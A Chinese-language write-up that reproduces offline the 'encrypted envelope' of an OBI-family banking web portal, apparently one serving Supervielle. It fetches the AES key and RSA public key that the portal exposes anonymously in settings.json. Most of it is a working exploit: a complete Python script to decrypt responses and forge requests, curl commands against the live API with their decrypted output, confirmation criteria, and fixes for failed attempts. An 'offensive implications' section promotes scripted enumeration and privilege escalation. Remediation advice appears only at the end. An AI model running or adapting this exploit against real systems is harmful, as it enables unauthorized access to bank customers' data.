# OBI BFF「加密信封」双向离线复现（解响应 + 伪造请求）

> 结论：`{data}` 信封不是安全边界。响应解密密钥 `aesKey` 与请求加密公钥 `publicKey`
> 都在匿名可读的 `assets/environment-specific-settings/settings.json` 里，
> 所以任何能拿到响应的人都能解出明文，任何人也能造出通过信封校验的请求。

## 0. 前置条件

- 目标为 OBI 系 SPA + BFF：API 前缀 `/obi/<module>/api/`，静态资源 `/obi/<module>/assets/`。
- 公网可达，**无需账号 / Cookie / Authorization / API Key**。
- 本机有代理时 `curl --noproxy '*'`（Python 用 `trust_env=False`），否则会拿到代理页。
- **HTTP 发送用 curl**：该边缘会按 TLS 指纹重置 python/urllib3 连接
  （`RemoteDisconnected('Remote end closed connection without response')`），
  Python 只负责本地 RSA/AES 运算。

## 1. 取公开的密钥材料

```bash
curl -sS --noproxy '*' -m 25 \
  "https://<HOST>/obi/usuarios/assets/environment-specific-settings/settings.json" \
  -o cfg.json
python3 - <<'PY'
import json
d=json.load(open('cfg.json'))
for k in ('aesKey','publicKey','prefijoSoftToken','backendUrl'):
    v=d.get(k)
    print(k, 'len=', len(str(v)), 'prefix=', str(v)[:10])
PY
```

期望：HTTP 200、`application/json`，含 `aesKey`（16 字节 ASCII）、
`publicKey`（RSA-2048 SPKI，base64 DER）、`prefijoSoftToken`（通常 `sts_`）。
本环境实测值已脱敏，复现时从目标自身的 settings.json 现场读取。

## 2. 信封格式（实测）

| 方向 | 算法 | 细节 |
|---|---|---|
| 响应 | AES-128-CBC | `body = {"data":"<base64(ciphertext)>"}`；`key = aesKey 原始字节`；`IV = key`；PKCS7 |
| 请求 | RSA-OAEP | `data = base64(RSA-OAEP(MGF1(SHA256), SHA256, label=None)(plaintext_utf8))`，再包成 `{"data":"..."}` |

## 3. 脚本：obi_envelope.py

```python
#!/usr/bin/env python3
# 用法:
#   python3 obi_envelope.py <HOST> dec  <response.json>
#   python3 obi_envelope.py <HOST> forge '<plaintext>' <out_body.json>
import base64, json, subprocess, sys
from cryptography.hazmat.primitives import serialization, hashes, padding as sympad
from cryptography.hazmat.primitives.asymmetric import padding as apad
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

def load_cfg(host):
    url = (f"https://{host}/obi/usuarios/assets/"
           "environment-specific-settings/settings.json")
    raw = subprocess.check_output(["curl", "-sS", "--noproxy", "*", "-m", "25", url])
    return json.loads(raw)

def decrypt(cfg, b64):
    key = cfg["aesKey"].encode()[:16]
    d = Cipher(algorithms.AES(key), modes.CBC(key)).decryptor()
    pt = d.update(base64.b64decode(b64)) + d.finalize()
    u = sympad.PKCS7(128).unpadder()
    return json.loads((u.update(pt) + u.finalize()).decode("utf-8"))

def envelope(cfg, plain):
    pub = serialization.load_der_public_key(base64.b64decode(cfg["publicKey"]))
    ct = pub.encrypt(
        plain.encode("utf-8"),
        apad.OAEP(mgf=apad.MGF1(algorithm=hashes.SHA256()),
                  algorithm=hashes.SHA256(), label=None))
    return base64.b64encode(ct).decode()

def maybe_decrypt(cfg, obj):
    """响应既可能是明文 JSON，也可能是 {"data":"<envelope>"}"""
    if isinstance(obj, dict) and set(obj.keys()) == {"data"}:
        return decrypt(cfg, obj["data"])
    return obj

if __name__ == "__main__":
    host, action = sys.argv[1], sys.argv[2]
    cfg = load_cfg(host)
    if action == "dec":
        resp = json.load(open(sys.argv[3]))
        print(json.dumps(maybe_decrypt(cfg, resp), ensure_ascii=False, indent=2))
    elif action == "forge":
        plain, out = sys.argv[3], sys.argv[4]
        json.dump({"data": envelope(cfg, plain)}, open(out, "w"))
        print("written", out)
    else:
        sys.exit("action must be dec|forge")
```

## 4. 判据：怎么确认「信封已被服务端接受」

实测两条只读路径（无 PII、无写副作用）：

### 4.1 解响应

```bash
curl -sS --noproxy '*' -m 25 -H 'X-Canal: mobile' -H 'Accept: application/json' \
  "https://<HOST>/obi/usuarios/api/configuraciones/autogestion" -o r_auto.json
python3 obi_envelope.py <HOST> dec r_auto.json
```

本环境回显（395B 密文 → 明文，PKCS7 填充完整）：

```json
{"cambio_clave_habilitado":false,
 "mensaje_no_disponible":"...únicamente desde la App Supervielle...",
 "biometria":0,"soft_token":0,"clave_canales":0,
 "challenge_clave_canales":"KeyChannel"}
```

### 4.2 伪造请求

```bash
python3 obi_envelope.py <HOST> forge 'sts_999999999' body.json
curl -sS --noproxy '*' -m 25 -X POST \
  "https://<HOST>/obi/usuarios/api/softToken/habilitado" \
  -H 'Content-Type: application/json' -H 'X-Canal: obi' -H 'X-Aplicacion: fe-usuarios' \
  --data-binary @body.json -o r_forge.json -w '[%{http_code} %{size_download}B]\n'
python3 obi_envelope.py <HOST> dec r_forge.json
```

本环境回显：HTTP 404（响应仍是 AES 信封），解密后：

```json
{"estado":"NotFound","codigo":404,"tipo":"negocio",
 "detalle":"Ha ocurrido un error inesperado.",
 "errores":[{"codigo":"404","titulo":"Algo salió mal durante la solicitud.",
             "origen":"SoftTokenController",
             "detalle":"El token no esta habilitado.",
             "spvtrack_id":"<REDACTED>"}]}
```

关键点：服务端**已经完成 RSA 解密并进入业务控制器**（有 `origen` / `spvtrack_id`），
而不是返回信封本身的错误（"data 非法 / 长度非法 / 无法解密"）。

### 4.3 判定表

| 观察 | 判定 |
|---|---|
| settings.json 200 且含 `aesKey` + `publicKey` | 密钥材料公开，信封可完全离线复现 |
| `{"data":...}` 解密出合法 JSON，PKCS7 去填充无异常 | 响应加密已破，可读全部业务数据 |
| 伪造信封 POST → 业务错误（带 `origen`/`spvtrack_id`/业务 `codigo`） | 请求信封已被接受，前端加密层被绕过 |
| 伪造信封 POST → 400 `data` invalid / 解密失败 | 信封实现不同或参数错（见第 6 节） |
| 返回 HTML / SPA 首页 / 502 | 代理或 WAF 介入，本次判据无效 |
| 同一伪造体对真实与不存在 id 都返回同样结构 | 说明校验点在后端业务层，信封不是鉴权边界 |

## 5. 进攻侧含义

1. **中间人/日志/抓包位置即可读全量响应**：静态 aesKey + IV=key，无前向保密语义。
2. **零成本自造"合法"请求**：无需逆向 JS、无需浏览器环境、无需签名/时间戳/设备指纹，
   可直接脚本化枚举与越权（信封对自动化毫不设防）。
3. **不要把"回 403/404"当作被拦截**：应看错误来源是信封层还是业务层；
   业务层错误恰恰证明信封已成功解密。
4. 该缺陷对同族 OBI 门户通用——判据是「静态 settings.json 是否匿名下发 aesKey/publicKey」。

## 6. 失败常见原因

| 现象 | 原因 |
|---|---|
| `RemoteDisconnected` / 连接被重置 | python/urllib3 TLS 指纹被边缘识别 → 改用 curl 发请求 |
| 解密出乱码或 padding error | 用了 AES-256 / GCM / 零 IV；应为 AES-128-CBC、**IV=key**、PKCS7 |
| `aesKey` 直接当字符串按 hex 解 | 它是 16 字节 ASCII 原文（`zyZp...` 形态），不是 hex |
| RSA 加密后 400 data invalid | 用了 PKCS1v15 或 SHA1；应 OAEP(MGF1-SHA256, SHA256, label=None)，且外层必须 `{"data":"..."}` |
| settings.json 404 / 返回 index.html | SPA 部署前缀不同（`/obi/usuarios` vs `/obi/referidos` 等），需按主 bundle 实际路径取 |
| 200 但解不出 | 响应可能是明文 JSON，不是所有端点都走信封；先判 `set(keys)=={"data"}` |

## 7. 修复建议

1. 不要把用于响应解密的对称密钥放到匿名可读的静态资源；改为会话级密钥
   （服务端下发、按会话轮换、与登录态绑定）。
2. 请求侧不要用"前端持有公钥"作为完整性/来源证明；引入服务端可验证的会话凭证与签名，
   并对 `id_persona` 等主体字段做归属校验。
3. 若信封仅用于防爬/防篡改，应明确其威胁模型，不要把它当鉴权边界；
   敏感接口仍需独立的用户态鉴权与对象级授权。